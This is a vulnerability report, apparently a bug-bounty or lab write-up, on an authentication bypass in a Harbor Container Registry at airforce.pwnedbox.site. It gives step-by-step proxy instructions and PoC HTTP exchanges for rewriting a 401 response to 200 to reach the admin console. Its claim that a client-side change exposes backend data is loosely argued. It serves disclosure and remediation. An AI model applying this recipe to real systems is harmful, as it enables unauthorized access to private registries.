## Title
Harbor Container Registry - Administrator Authentication Bypass via Response Manipulation

## Description
**Affected URL:** https://airforce.pwnedbox.site/api/v2.0/users/current (initiated from https://airforce.pwnedbox.site/)

A broken authentication vulnerability exists in the login flow of Harbor Container Registry on `airforce.pwnedbox.site`. During sign-in, the frontend queries `GET /api/v2.0/users/current` to check authentication state, receiving `HTTP/2 401 Unauthorized` for invalid credentials. Because the client relies solely on the HTTP status code to grant access without enforcing server-side session validation, changing the response status from `401 Unauthorized` to `200 OK` with an empty JSON object (`{}`) bypasses authentication and grants full `admin` access.

## Steps to Reproduce
1. Navigate to `https://airforce.pwnedbox.site/`, enter `admin` with any invalid password, and click **SIGN IN**.
2. Intercept the server response to `GET /api/v2.0/users/current` in a proxy tool (e.g., Burp Suite).
3. Change the status line from `HTTP/2 401 Unauthorized` to `HTTP/2 200 OK` and replace the error body with `{}`.
4. Forward the modified response and observe immediate access to the Harbor Administration dashboard as `admin`.

## POC (Proof of Concept)
**Target Endpoint:** `https://airforce.pwnedbox.site/api/v2.0/users/current`

**HTTP Request:**
```http
GET /api/v2.0/users/current HTTP/2
Host: airforce.pwnedbox.site
Accept: application/json
Origin: [https://airforce.pwnedbox.site](https://airforce.pwnedbox.site)
Referer: [https://airforce.pwnedbox.site/](https://airforce.pwnedbox.site/)
```

**Original HTTP Response:**
```http
HTTP/2 401 Unauthorized
Content-Type: application/json; charset=utf-8

{
  "errors": [
    {
      "code": "UNAUTHORIZED",
      "message": "UnAuthorize"
    }
  ]
}
```

**Manipulated HTTP Response:**
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8

{}
```

**Visual Evidence:**
- Harbor login screen (`airforce.pwnedbox.site`) submitting invalid credentials for `admin`.
  <img width="1738" height="913" alt="image" src="https://github.com/user-attachments/assets/f994377d-3b96-479a-8cfe-e4291808b26d" /><br><br>

- Proxy capture showing `GET /api/v2.0/users/current` modified from `401 Unauthorized` to `200 OK` with an empty `{}` body.
  <img width="1227" height="520" alt="image" src="https://github.com/user-attachments/assets/b7bb3d61-338d-40c5-9141-bed4c8a22616" /><br>
  <img width="1220" height="506" alt="image" src="https://github.com/user-attachments/assets/5aae8b7a-15fe-478d-9496-83139ca2c990" /><br><br>

- Authenticated Harbor Administration console showing active `admin` access to private projects (`afnet/airfield-ops`), `148` repositories, `812 GB` of storage, and user configurations.
  <img width="1871" height="585" alt="Screenshot 2026-12-01 210430" src="https://github.com/user-attachments/assets/862a97eb-a27d-48e9-9fce-3a4561fb0e4b" /><br>


## Impact
Because authentication relies on the HTTP status code rather than server-side session state:
- **Complete Administrator Authentication Bypass:** Any unauthenticated attacker can bypass the login screen without valid credentials and access the Harbor Administration console as `admin`.
- **Unauthorized Registry & Data Exposure:** Attackers gain visibility into private container projects (`afnet/airfield-ops`), `148` repositories, system logs, replication rules, and user accounts.

## Remediation
1. **Enforce Server-Side Session Validation:** Issue a cryptographically signed session cookie (`Set-Cookie` with `HttpOnly`, `Secure`, and `SameSite=Strict`) upon valid credential verification and validate it on every request instead of trusting a `200 OK` status code on the client.
2. **Validate User Session Data:** Require `GET /api/v2.0/users/current` to return verified user session attributes from the backend and reject empty `{}` responses on the frontend.
3. **Protect Backend APIs:** Enforce strict server-side authentication and role-based access control (RBAC) across all `/api/v2.0/*` endpoints.
